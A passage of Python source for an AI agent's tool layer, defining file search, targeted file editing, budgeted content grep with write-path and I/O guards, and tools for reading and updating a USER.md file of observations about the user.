        managed_root, managed_prefix = _managed_workspace_scope(path)
        index_root = managed_root or path
        index = get_workspace_index(index_root)
        cursor = ""
        while True:
            page = index.inventory(
                cursor=cursor,
                limit=100,
                prefix=managed_prefix or "",
            )
            for item in page["items"]:
                if item.get("kind") == "directory":
                    continue
                relative = str(item["path"])
                name = os.path.basename(relative)
                scoped_relative = relative
                if managed_prefix and relative.startswith(managed_prefix + "/"):
                    scoped_relative = relative[len(managed_prefix) + 1:]
                if fnmatch.fnmatch(name, pattern) or fnmatch.fnmatch(scoped_relative, pattern):
                    matches.append(os.path.join(index_root, *relative.split("/")))
                    if len(matches) >= result_cap:
                        return (
                            "\n".join(matches)
                            + f"\n...[capped at {result_cap} results; catalog-backed]"
                        )
            if not page.get("has_more") or not page.get("next_cursor"):
                break
            cursor = str(page["next_cursor"])
        return "\n".join(matches) if matches else f"No files matching '{pattern}' in {path}"
    except Exception as e:
        return f"Search failed safely: {e}"


@register_tool(
    "edit_file",
    "Make targeted edits to a file. Supports four operations: "
    "'replace' (find old_text and replace with new_text), "
    "'insert' (insert new_text at a line number), "
    "'delete' (delete lines from start_line to end_line inclusive). "
    "'json_merge' (deep-merge json_updates into an existing JSON object). "
    "For replace, old_text must match exactly one location (whitespace-sensitive) "
    "and new_text must be provided (it may be an explicit empty string to remove "
    "the match). For insert, new_text must be provided and non-empty.",
    category="filesystem",
    parallel_safe=False,
)
def edit_file(path: str, operation: str, old_text: str = "",
              new_text: Optional[str] = None, line: int = 0,
              start_line: int = 0, end_line: int = 0,
              json_updates: Optional[dict] = None) -> str:
    """Targeted file editing without full rewrite."""
    op = str(operation or "").lower().strip()
    if op == "replace":
        if not old_text:
            return "Error: 'old_text' is required for replace operation"
        if new_text is None:
            return "Error: 'new_text' is required for replace operation"
    elif op == "insert":
        if new_text is None:
            return "Error: 'new_text' is required for insert operation"
        if line < 1:
            return "Error: 'line' must be >= 1 for insert operation"
    elif op == "delete":
        if start_line < 1 or end_line < start_line:
            return "Error: need valid start_line and end_line (1-indexed, end >= start)"
    elif op == "json_merge":
        if not isinstance(json_updates, dict) or not json_updates:
            return "Error: 'json_updates' must be a non-empty object for json_merge"
    else:
        return (
            f"Error: unknown operation '{operation}'. Use 'replace', "
            "'insert', 'delete', or 'json_merge'."
        )

    validated = _validate_agent_write_path(path)
    if validated is None:
        return f"BLOCKED: Path '{path}' is outside allowed directories ({', '.join(_ALLOWED_AGENT_PREFIXES)})"
    scoped_block = _current_task_write_scope_block(validated)
    if scoped_block:
        return scoped_block
    path = validated
    # Wave 4 F9: pre-edit checkpoint. Swallows errors.
    _capture_checkpoint(path, "edit_file")
    sha_before, size_before = _sha256_file(path)
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            content = f.read()
            lines = content.splitlines(keepends=True)
    except FileNotFoundError:
        return f"File not found: {path}"
    except Exception as e:
        return f"Error reading {path}: {e}"

    original_len = len(lines)
    if op == "replace":
        count = content.count(old_text)
        if count == 0:
            preview = content[:500] if len(content) < 2000 else content[:200]
            return (f"Error: old_text not found in {path}. "
                    f"File starts with:\n{preview}")
        if count > 1:
            return (f"Error: old_text matches {count} locations in {path}. "
                    f"Include more surrounding context to make the match unique.")
        content = content.replace(old_text, new_text, 1)

    elif op == "insert":
        idx = min(line - 1, len(lines))
        # Phase 7.4: a file whose final line lacks a trailing newline used
        # to glue with the inserted text — "line2" + "new\n" → "line2new\n".
        # We terminate every preceding line first so insertion lands on a
        # clean line boundary.
        if idx > 0 and lines and not lines[idx - 1].endswith("\n"):
            lines[idx - 1] = lines[idx - 1] + "\n"
        insert_text = new_text if new_text.endswith("\n") else new_text + "\n"
        lines.insert(idx, insert_text)
        content = "".join(lines)

    elif op == "delete":
        s = max(0, start_line - 1)
        e = min(len(lines), end_line)
        del lines[s:e]
        content = "".join(lines)

    elif op == "json_merge":
        try:
            document = json.loads(content)
        except (TypeError, ValueError, json.JSONDecodeError) as exc:
            return f"Error: existing JSON is invalid in {path}: {exc}"
        if not isinstance(document, dict):
            return f"Error: json_merge requires a JSON object in {path}"

        def _deep_merge(target, updates):
            for key, value in updates.items():
                if (
                    isinstance(value, dict)
                    and isinstance(target.get(key), dict)
                ):
                    _deep_merge(target[key], value)
                else:
                    target[key] = value

        _deep_merge(document, json_updates)
        content = json.dumps(document, ensure_ascii=False, indent=2) + "\n"

    static_scope_block = _static_write_allowed_scope_block(
        path, content, require_existing_refs=True)
    if static_scope_block:
        return static_scope_block

    try:
        with _path_write_lock(path):
            _atomic_write_text(path, content)
        # Phase 10.9c: invalidate any cached line index.
        _invalidate_line_index(path)
        new_lines = content.count("\n") + (0 if content.endswith("\n") else 1)
        sha_after, size_after = _sha256_file(path)
        _publish_file_changed(
            path, "edit",
            sha256_before=sha_before, size_before=size_before,
            sha256_after=sha_after, size_after=size_after,
        )
        return f"OK: {path} edited ({op}). {original_len} -> {new_lines} lines."
    except Exception as e:
        return f"Error writing {path}: {e}"


def _grep_include_filters(include: str):
    """Compile grep include filters.

    Historically ``include`` meant only comma-separated extensions. Review
    agents also pass exact names like ``index.html`` and globs like
    ``pages/*.html``; treating those as the extension ``.index.html`` silently
    skipped the target file.
    """
    exts = set()
    globs = []
    names = set()
    for raw in str(include or "").split(","):
        item = raw.strip().replace("\\", "/").lower()
        if not item:
            continue
        if "/" in item or "*" in item or "?" in item:
            globs.append(item)
            continue
        if item.startswith(".") or "." not in item:
            exts.add(item if item.startswith(".") else f".{item}")
            continue
        names.add(item)
    return exts, globs, names


def _grep_include_matches(fpath: str, root_path: str, filters) -> bool:
    exts, globs, names = filters
    if not exts and not globs and not names:
        return True
    fname = os.path.basename(fpath).lower()
    ext = os.path.splitext(fname)[1].lower()
    if ext in exts or fname in names:
        return True
    try:
        rel = os.path.relpath(fpath, root_path)
    except ValueError:
        rel = fname
    rel = rel.replace("\\", "/").lower()
    if rel in names:
        return True
    return any(fnmatch.fnmatch(fname, pat) or fnmatch.fnmatch(rel, pat)
               for pat in globs)


@register_tool(
    "grep_files",
    "Search file CONTENTS for a pattern (regex or literal string). "
    "Returns matching lines with file paths and line numbers. "
    "Use for targeted regex checks; broad discovery should use workspace_search. "
    "Directory scans stop at explicit file, byte, and time budgets.",
    category="filesystem",
)
def grep_files(pattern: str, path: str = "/opt/models", max_results: int = 50,
               include: str = "", context_lines: int = 0,
               max_scan_files: int = 5000, max_scan_mb: int = 64,
               max_seconds: int = 10) -> str:
    """Search file contents by regex pattern."""
    if not str(pattern or "").strip():
        return (
            "ERROR: grep_files requires a non-empty pattern. If you already "
            "know the exact file path, use read_file instead."
        )
    validated = _validate_agent_read_path(path)
    if validated is None:
        return f"BLOCKED: Path '{path}' is outside allowed directories ({', '.join(_ALLOWED_AGENT_PREFIXES)})"
    path = validated
    import re as _re
    matches = []
    try:
        regex = _re.compile(pattern, _re.IGNORECASE)
    except _re.error:
        regex = _re.compile(_re.escape(pattern), _re.IGNORECASE)

    skip_dirs = {
        ".git", ".hg", ".svn", "__pycache__", "node_modules", ".venv",
        "venv", "cache", "caches", ".cache", ".mypy_cache",
        ".pytest_cache", ".ruff_cache", ".tox", "build", "dist",
        "target", "coverage", "outputs", "output", "downloads", "tmp",
        "temp", "vendor", "vendors", "third_party",
    }
    # Phase 7.4: model-weight extensions are enormous binary blobs; grepping
    # them yields nothing useful and burns minutes. The default path is
    # /opt/models so these were the common case we kept tripping over.
    skip_exts = {".pyc", ".so", ".dll", ".exe", ".bin", ".png", ".jpg",
                 ".gif", ".pdf", ".zip", ".tar", ".gz", ".whl",
                 ".safetensors", ".gguf", ".pt", ".onnx", ".npz",
                 ".pkl", ".ckpt"}

    include_filters = _grep_include_filters(include)
    import time as _scan_time
    scan_started = _scan_time.monotonic()
    scan_file_cap = max(1, min(int(max_scan_files), 50_000))
    scan_byte_cap = max(1, min(int(max_scan_mb), 512)) * 1024 * 1024
    scan_second_cap = max(1, min(int(max_seconds), 60))
    scanned_files = 0
    scanned_bytes = 0
    skipped_oversized = 0
    scan_stop = ""
    io_lease = None

    managed_root, managed_prefix = _managed_workspace_scope(path)
    if managed_root and os.path.isdir(path):
        if not managed_prefix and not str(include or "").strip():
            return (
                "BLOCKED: broad managed-workspace grep would rescan the entire "
                "tree. Use workspace_search for indexed path/symbol/text search, "
                "or supply one narrow subdirectory/include filter."
            )
        scan_file_cap = min(scan_file_cap, 1000)
        scan_byte_cap = min(scan_byte_cap, 16 * 1024 * 1024)
        scan_second_cap = min(scan_second_cap, 4)
        try:
            from agent.resource_guard import ResourceGuardError, acquire_io_lease
            io_lease = acquire_io_lease(managed_root, "managed_grep")
        except ResourceGuardError as exc:
            return f"BLOCKED: managed grep deferred by host I/O guard: {exc}"

    def finish(value: str) -> str:
        if io_lease is not None:
            io_lease.close()
        return value

    # Agents commonly know the exact file already and pass it as ``path``.
    # os.walk(file_path) yields nothing, which previously returned the
    # misleading "No matches" result and sent repair agents into repeated
    # grep/read loops. Support both a directory root and one exact file.
    if os.path.isfile(path):
        include_root = os.path.dirname(path) or "."
        walk_entries = [(include_root, [], [os.path.basename(path)])]
    else:
        include_root = path
        walk_entries = os.walk(path)

    for root, dirs, files in walk_entries:
        dirs[:] = [
            d for d in dirs
            if d not in skip_dirs and (not d.startswith(".") or d == ".github")
        ]
        for fname in files:
            if scanned_files % 64 == 0 and io_lease is not None:
                pressure = io_lease.checkpoint()
                if pressure:
                    scan_stop = f"host I/O pressure ({pressure})"
                    break
            if _scan_time.monotonic() - scan_started >= scan_second_cap:
                scan_stop = f"time budget ({scan_second_cap}s)"
                break
            if scanned_files >= scan_file_cap:
                scan_stop = f"file budget ({scan_file_cap})"
                break
            ext = os.path.splitext(fname)[1].lower()
            if ext in skip_exts:
                continue
            fpath = os.path.join(root, fname)
            if not _grep_include_matches(fpath, include_root, include_filters):
                continue
            try:
                file_bytes = int(os.path.getsize(fpath))
                if file_bytes > 8 * 1024 * 1024:
                    skipped_oversized += 1
                    continue
                if scanned_bytes + file_bytes > scan_byte_cap:
                    scan_stop = f"byte budget ({max(1, int(max_scan_mb))} MiB)"
                    break
                scanned_files += 1
                scanned_bytes += file_bytes
                with open(fpath, "r", encoding="utf-8", errors="replace") as f:
                    if context_lines > 0:
                        # Phase 7.4: previously the state machine gated new
                        # matches on ``after_needed == 0``, so a match at
                        # line N+1 right after one at line N was silently
                        # dropped. The rewrite keeps a simple list of all
                        # (line_no, text) seen recently and a list of
                        # pending match ranges; a pending range is flushed
                        # when its after-window (match_line + context)
                        # drops below the current line (or at EOF). Two
                        # overlapping matches merge into a single combined
                        # block so the output doesn't double-count
                        # context lines.
                        window = context_lines
                        buf = collections.deque(maxlen=window + 1)
                        pending = []  # list of [match_line, after_until]
                        local_all_lines = {}

                        def _flush_pending_through(upto):
                            """Emit any pending blocks whose after-window
                            has closed by ``upto``. Merges consecutive
                            overlapping blocks into one."""
                            flushed = []
                            i = 0
                            while i < len(pending):
                                m_line, after_until = pending[i]
                                if after_until > upto:
                                    break
                                # Look ahead for overlap
                                j = i
                                last_line = after_until
                                while j + 1 < len(pending) and pending[j + 1][0] <= last_line:
                                    last_line = max(last_line, pending[j + 1][1])
                                    j += 1
                                start = max(1, pending[i][0] - window)
                                end = min(last_line, upto)
                                block_lines = []
                                for ln in range(start, end + 1):
                                    txt = local_all_lines.get(ln)
                                    if txt is None:
                                        continue
                                    marker = ">" if any(p[0] == ln for p in pending[i:j+1]) else " "
                                    block_lines.append(f"  {marker}{ln}: {txt.rstrip()}")
                                flushed.append((pending[i][0], block_lines))
                                i = j + 1
                            del pending[:i]
                            for m_line, block in flushed:
                                matches.append(f"{fpath}:{m_line}:\n" + "\n".join(block))
                                if len(matches) >= max_results:
                                    return True
                            return False

                        capped = False
                        for i, file_line in enumerate(f, 1):
                            local_all_lines[i] = file_line
                            buf.append((i, file_line))
                            # Drop old lines no longer needed by pending
                            # blocks to bound memory.
                            if not pending and len(local_all_lines) > window + 1:
                                oldest = i - window
                                for k in list(local_all_lines):
                                    if k < oldest:
                                        del local_all_lines[k]
                            if regex.search(file_line):
                                pending.append([i, i + window])
                            if _flush_pending_through(i - window):
                                capped = True
                                break
                        if not capped:
                            last_line_no = max(local_all_lines) if local_all_lines else 0
                            _flush_pending_through(last_line_no)
                        if capped or len(matches) >= max_results:
                            return finish("\n".join(matches) + (
                                f"\n...[capped at {max_results}]"
                                if len(matches) >= max_results else ""
                            ))
                    else:
                        for i, file_line in enumerate(f, 1):
                            if regex.search(file_line):
                                matches.append(f"{fpath}:{i}: {file_line.rstrip()}")
                                if len(matches) >= max_results:
                                    return finish(
                                        "\n".join(matches)
                                        + f"\n...[capped at {max_results}]"
                                    )
            except (OSError, UnicodeDecodeError):
                continue

        if scan_stop:
            break

    result = "\n".join(matches) if matches else f"No matches for '{pattern}' in {path}"
    if scan_stop:
        result += (
            f"\n...[scan stopped at {scan_stop}; files={scanned_files}, "
            f"bytes={scanned_bytes}. Use workspace_search or narrow path/include.]"
        )
    elif skipped_oversized:
        result += f"\n...[skipped {skipped_oversized} files over 8 MiB]"
    return finish(result)


# ── Wave 11.J11 — USER.md user-modeling tools ────────────────


@register_tool(
    "user_md_read",
    "Wave 11.J11. Read the USER.md user-modeling document — a small "
    "Honcho-style markdown file containing observations about the "
    "user (preferences, communication style, ongoing context). The "
    "agent reads this at session start to understand the user, and "
    "appends new observations between turns via user_md_append.",
    category="memory",
    parallel_safe=True,
)
def user_md_read() -> str:
    try:
        from agent.agent_user_modeling import read_user_md
    except Exception as e:
        return f"ERROR: import failed: {e}"
    content = read_user_md()
    if not content:
        return ("USER.md is empty or missing. Path: " +
                str(__import__('agent.agent_user_modeling',
                                fromlist=['_default_path'])._default_path()))
    return content


@register_tool(
    "user_md_append",
    "Wave 11.J11. Append a single timestamped observation paragraph "
    "to USER.md. Use after a turn when you've learned something new "
    "about the user worth remembering across sessions. Returns the "
    "path + bytes appended; flags compaction_hint=True when the "
    "file exceeds TQ_USER_MD_MAX_KB (default 64 KiB).",
    category="memory",
    parallel_safe=False,
)
def user_md_append(observation: str) -> str:
    import json as _json
    try:
        from agent.agent_user_modeling import append_user_md
    except Exception as e:
        return f"ERROR: import failed: {e}"
    return _json.dumps(append_user_md(observation))


@register_tool(
    "auto_mode_classify",
    "Wave 11.J18. Classify a user message to suggest the best agent "
    "profile to handle it. Returns {profile, confidence, method, "
    "scores}. method ∈ {keyword, embedding, default, disabled}. "
    "Useful for orchestrators that route incoming messages to "
    "specialized peers (browser-agent / vision-agent / pixel-agent / "
    "code-reviewer / etc.) without an LLM call.",
    category="memory",
    parallel_safe=True,
)
def auto_mode_classify(message: str) -> str:
    import json as _json
    try:
        from agent.agent_auto_mode import classify
    except Exception as e:
        return f"ERROR: import failed: {e}"
    return _json.dumps(classify(message).to_dict())


@register_tool(
    "user_md_write",
    "Wave 11.J11. Replace USER.md with the given content. Use for "
    "compaction (after summarizing old observations) or initial "
    "population. NOT for general note-taking — prefer user_md_append "
    "to preserve history.",
    category="memory",
    parallel_safe=False,
)
def user_md_write(content: str) -> str:
    import json as _json
    try:
        from agent.agent_user_modeling import write_user_md
    except Exception as e:
        return f"ERROR: import failed: {e}"
    return _json.dumps(write_user_md(content))
